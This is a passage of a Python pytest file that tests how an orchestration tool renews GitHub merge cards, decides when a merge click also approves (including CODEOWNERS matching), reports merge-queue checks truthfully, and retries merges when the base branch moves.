    t = _look(root)
    assert prepared == []
    assert t["questions"] == before and not history.asked_here(root, t, t["questions"][0])


def test_a_merge_card_that_loses_its_proof_during_the_renewal_is_left_alone(tk, run, gh, monkeypatch):
    root, tid = tk
    _synced_card(root, run, tid)
    card = _q(root, tid)
    summary = ghmerge.summary

    def meanwhile(url, head):  # taken back here, then opened again through sync, word for word
        tickets.take_back(root, tid, "q1", "Not needed", "agent:x")
        _sync_rewrites(root, tid, lambda t: t.update(questions=[card]))
        return summary(url, head)

    monkeypatch.setattr(ghmerge, "summary", meanwhile)
    _moved(gh, GREEN)
    t = _look(root)
    assert t["questions"] == [card] and not history.asked_here(root, t, card)


def test_needs_looks_at_the_pull_request_of_an_open_merge_card(tk, run, gh, monkeypatch):
    from orch import stuck

    root, tid = tk
    assert _ask(run, tid)[0] == 0
    looks = []
    monkeypatch.setattr(stuck, "_spawn_look", looks.append)
    assert stuck._unmerged_rows(root, tickets.list_all(root), 10_000.0) == [] and looks == [root]


def test_the_new_card_keeps_the_step_it_belongs_to(tk, run, gh):
    """ORCH-5881: a card tied to a step with --check stays tied after a new commit replaces it."""
    root, tid = tk
    FakeGh.tid = tid
    assert run("check", "add", tid, "Release it", "--by", "agent:x")[0] == 0
    assert _ask(run, tid, "--check", "c1")[0] == 0
    _moved(gh, GREEN)
    (q,) = _open(_look(root))
    assert q["id"] == "q2" and tickets.checks_of(q) == ["c1"]


def test_a_removed_step_never_blocks_the_new_card(tk, run, gh):
    root, tid = tk
    FakeGh.tid = tid
    assert run("check", "add", tid, "Release it", "--by", "agent:x")[0] == 0
    assert _ask(run, tid, "--check", "c1")[0] == 0
    assert run("check", "remove", tid, "c1", "--by", "agent:x")[0] == 0
    _moved(gh, GREEN)
    (q,) = _open(_look(root))
    assert q["id"] == "q2" and tickets.checks_of(q) == []


# ORCH-6405: the person's review is added only when the card said that the click gives it


def _says(root, tid, qid="q1"):
    return ghmerge.APPROVE_WORDS in (_q(root, tid, qid)["card"]["preview"].get("paras") or [])


def _posts(gh):
    return [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]]


@pytest.mark.parametrize(
    ("decision", "owners", "files", "said"),
    [
        ("", "/.github/CODEOWNERS @pat\n", [".github/CODEOWNERS"], True),
        ("", "/docs/ @pat\n", ["src/a.py"], False),
        ("REVIEW_REQUIRED", None, ["src/a.py"], True),
        ("", None, ["src/a.py"], False),
    ],
)
def test_the_card_says_when_the_click_also_approves(tk, run, gh, decision, owners, files, said):
    root, tid = tk
    gh.decision, gh.codeowners, gh.listed = decision, owners, [{"filename": f} for f in files]
    assert _ask(run, tid)[0] == 0
    assert _says(root, tid) is said


def test_a_helpers_own_reason_does_not_hide_the_review(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 10")]
    assert _ask(run, tid, "--why", "Please merge.")[0] == 0
    assert _says(root, tid)


def test_a_card_that_said_nothing_adds_no_review(tk, run, gh):
    root, tid = tk
    gh.codeowners = None
    assert _ask(run, tid)[0] == 0
    gh.merge_rc, gh.merge_err = 1, "the base branch policy prohibits the merge"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert not _posts(gh) and len(gh.merges) == 1
    assert _q(root, tid)["decision"]["action"] == "send_back"


def test_merge_adds_no_review_unless_told_to(gh):
    gh.review = "REVIEW_REQUIRED"
    ghmerge.merge(PR, HEAD)
    assert not _posts(gh)


@pytest.mark.parametrize(
    ("pattern", "path", "owned"),
    [
        ("*", "a/b.py", True),
        ("*.js", "web/x/app.js", True),
        ("/build/", "build/a/b", True),
        ("/build/", "src/build/a", False),
        ("apps/", "x/apps/a", True),
        ("docs/*", "docs/a.md", True),
        ("**/logs", "a/b/logs/x", True),
        ("/a.py", "b/a.py", False),
    ],
)
def test_codeowners_patterns(pattern, path, owned):
    assert ghmerge.owned_by_someone(f"# note\n{pattern} @pat\n", [path]) is owned


def test_only_orchs_own_words_in_orchs_own_place_count():
    words, why = ghmerge.APPROVE_WORDS, ghmerge.CI_WHY
    says = ghmerge.card_says_review
    assert says({"preview": {"paras": [words, "x"]}}) and says({"why": why})
    assert says({"why": why + ghmerge.RELEASE_WHY})
    assert not says({"preview": {"paras": ["a commit", words]}})
    assert not says({"why": why + " (only a docs fix)"}) and not says({})


# -- ORCH-6658: a renewed card never claims a full check that did not run -----------------------------------
def _queue_card(run, tid):
    """The card as the merge queue asks it, after a group of its own was green."""
    from orch import mergecards

    code, _, err = run(
        "ask", tid, f"Merge the CI change of ORCH-1? {mergecards.CLAIM}", "--link", "CI change", "--open", PR,
        "--merge", "--then", "It is merged on GitHub with your own login.", "--by", "agent:merge-queue",
    )  # fmt: skip
    assert code == 0, err
    FakeGh.current.calls.clear()


def _queue(monkeypatch, returncode=0, stderr=""):
    """A merge queue that is on; every `queue add` is recorded."""
    from orch import mergecards, mergequeue

    added = []

    def run_add(argv, **kw):
        added.append(argv[-6:])
        return subprocess.CompletedProcess(argv, returncode, "", stderr)

    monkeypatch.setattr(
        mergequeue.Queue, "add_args", lambda self, u, t: ["pull-requests", "queue", "add", u, "--ticket", t]
    )
    monkeypatch.setattr(
        mergecards, "subprocess", SimpleNamespace(run=run_add, SubprocessError=subprocess.SubprocessError)
    )
    return added


def test_a_renewed_card_without_a_merge_queue_says_only_its_own_checks_ran(tk, run, gh):
    from orch import mergecards

    root, tid = tk
    FakeGh.tid = tid
    _queue_card(run, tid)
    _moved(gh, GREEN)
    (q,) = _open(_look(root))
    assert q["action"]["head"] == NEW
    assert q["text"] == f"Merge the CI change of ORCH-1? {mergecards.LIGHT}"
    assert "queue group" not in json.dumps(q)
    assert q["facts"] == [mergecards.NO_FULL_CHECK, mergecards.NO_QUEUE]


def test_a_new_version_is_put_in_the_queue_and_the_card_says_checked_only_after_its_group(
    tk, run, gh, monkeypatch
):
    from orch import mergecards

    root, tid = tk
    FakeGh.tid = tid
    _queue_card(run, tid)
    added = _queue(monkeypatch)
    _moved(gh, GREEN)
    (q,) = _open(_look(root))
    assert added == [["queue", "add", PR, "--ticket", tid, "--check-only"]]
    assert mergecards.CLAIM not in q["text"] and q["facts"] == [mergecards.NO_FULL_CHECK, mergecards.ASKED]
    _look(root, 20_000.0)
    assert len(added) == 1  # one full check for one new version

    mergecards.checked(root, PR, NEW)  # the queue: the group of this version was green
    (q,) = _open(tickets.load(root, tid))
    assert q["id"] == "q3" and q["text"].endswith(mergecards.CLAIM) and q["action"]["head"] == NEW
    assert q["facts"] == [mergecards.QUEUE_CHECKED] and gh.merges == []
    mergecards.checked(root, PR, NEW)
    assert [x["id"] for x in _open(tickets.load(root, tid))] == ["q3"]  # nothing left to say


@pytest.mark.parametrize(
    "stderr, said",
    [("it is a draft", "NOT_RUNNING"), ("it was checked green in its own queue group already", "ALREADY")],
)
def test_a_full_check_the_queue_does_not_take_is_said(tk, run, gh, monkeypatch, stderr, said):
    from orch import mergecards

    root, tid = tk
    FakeGh.tid = tid
    _queue_card(run, tid)
    _queue(monkeypatch, returncode=2, stderr=stderr)
    _moved(gh, GREEN)
    (q,) = _open(_look(root))
    if said == "ALREADY":
        assert q["text"].endswith(mergecards.CLAIM) and mergecards.QUEUE_CHECKED in q["facts"]
    else:
        assert q["text"].endswith(mergecards.LIGHT)
        assert q["facts"] == [mergecards.NO_FULL_CHECK, mergecards.NOT_RUNNING]


def test_the_queue_leaves_a_helpers_card_for_the_version_it_checked(tk, run, gh):
    from orch import mergecards

    root, tid = tk
    FakeGh.tid = tid
    assert _ask(run, tid)[0] == 0
    mergecards.checked(root, PR, HEAD)
    assert [q["id"] for q in _open(tickets.load(root, tid))] == ["q1"]


# ------------------------------------------------- ORCH-6718 (#7328): another merge in the same seconds

BASE_MOVED = "GraphQL: Base branch was modified. Review and try the merge again. (mergePullRequest)\n"


def _base_moves(monkeypatch, gh, times, meanwhile=lambda: None):
    """The next `times` merges meet another merge in the base branch; meanwhile() runs after each."""
    left = {"n": times}

    def run(argv, **kw):
        if argv[1:3] == ["pr", "merge"] and left["n"]:
            left["n"] -= 1
            gh.calls.append(argv[1:])
            meanwhile()
            return subprocess.CompletedProcess(argv, 1, "", BASE_MOVED)
        return gh(argv, **kw)

    monkeypatch.setattr(ghmerge.subprocess, "run", run)


def _click(run, tid):
    return run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)


def test_a_click_that_meets_another_merge_tries_again(tk, run, gh, clock, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    _base_moves(monkeypatch, gh, 2)
    code, out, err = _click(run, tid)
    assert code == 0, out + err
    assert _q(root, tid)["decision"]["action"] == "approve" and gh.state == "MERGED"
    assert clock.slept == [3, 6] and len(gh.merges) == 3
    assert all(c[-2:] == ["--match-head-commit", HEAD] for c in gh.merges)


def test_other_merges_all_the_time_keep_the_card_open(tk, run, gh, clock, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    _base_moves(monkeypatch, gh, 10_000)
    code, out, err = _click(run, tid)
    assert code == 2 and "Base branch was modified" in out + err and "Merge failed" not in out + err
    q = _q(root, tid)
    assert q["answer"] is None and "decision" not in q
    assert sum(clock.slept) <= ghmerge.RETRY_FOR
    clock.slept.clear()
    with pytest.raises(ghmerge.BaseMoved):
        ghmerge.merge(PR, HEAD, retry_for=ghmerge.RETRY_PHONE)
    assert clock.slept == [3, 6, 12]  # a phone answer: a short while


def test_a_new_commit_between_two_tries_is_not_merged(tk, run, gh, clock, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    _base_moves(monkeypatch, gh, 1, lambda: setattr(gh, "head", NEW))
    assert _click(run, tid)[0] == 0
    d = _q(root, tid)["decision"]
    assert d["action"] == "send_back" and ghmerge.CHANGED in d["changes"][0]
    assert len(gh.merges) == 1 and gh.state == "OPEN"


@pytest.mark.parametrize(
    "check",
    [
        {"name": "ci", "status": "COMPLETED", "conclusion": "FAILURE"},
        {"name": "ci", "status": "IN_PROGRESS"},
    ],
)
def test_checks_that_no_longer_count_stop_the_next_try(tk, run, gh, clock, monkeypatch, check):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.rollup = GREEN
    _base_moves(monkeypatch, gh, 1, lambda: setattr(gh, "rollup", [check]))
    code, out, err = _click(run, tid)
    assert code == 2 and "have not all passed" in out + err
    assert _q(root, tid)["answer"] is None and len(gh.merges) == 1 and gh.state == "OPEN"


@pytest.mark.parametrize(
    "said",
    [
        "GraphQL: Head branch was modified. Review and try the merge again. (mergePullRequest)",
        "X Pull request acme/app#12 is not mergeable: the merge commit cannot be cleanly created.",
        'GraphQL: Required status check "ci" is expected. (mergePullRequest)',
        "X Pull request acme/app#12 is not mergeable: the base branch policy prohibits the merge.",
    ],
)
def test_any_other_answer_is_still_a_failure_at_once(gh, clock, said):
    gh.merge_rc, gh.merge_err = 1, said
    with pytest.raises(ghmerge.MergeFailed):
        ghmerge.merge(PR, HEAD)
    assert clock.slept == [] and len(gh.merges) == 1


def test_the_review_is_added_once_over_two_tries(gh, clock, monkeypatch):
    gh.review = "REVIEW_REQUIRED"
    # GitHub still shows the old decision on the second try: the review is not sent again
    _base_moves(monkeypatch, gh, 1, lambda: setattr(gh, "review", "REVIEW_REQUIRED"))
    assert ghmerge.merge(PR, HEAD, add_review=True)["already"] is False
    assert len([c for c in gh.calls if c[:3] == ["api", "-X", "POST"]]) == 1


def test_two_merge_clicks_wait_for_each_other(gh, monkeypatch):
    """The merge call holds a lock file of this computer; a lock that stays busy only delays the merge."""
    from orch import addons, procs

    lock = addons.home() / "github-merge.lock"
    free = []

    def run(argv, **kw):
        if argv[1:3] == ["pr", "merge"]:
            with procs.file_lock(lock, wait=0) as got:
                free.append(got)
        return gh(argv, **kw)

    monkeypatch.setattr(ghmerge.subprocess, "run", run)
    ghmerge.merge(PR, HEAD)
    assert free == [False]  # nobody else can merge meanwhile
    gh.state = "OPEN"
    monkeypatch.setattr(ghmerge, "TURN_WAIT", 0.05)
    with procs.file_lock(lock, wait=0) as got:
        assert got  # free again after the merge
        assert ghmerge.merge(PR, HEAD)["already"] is False
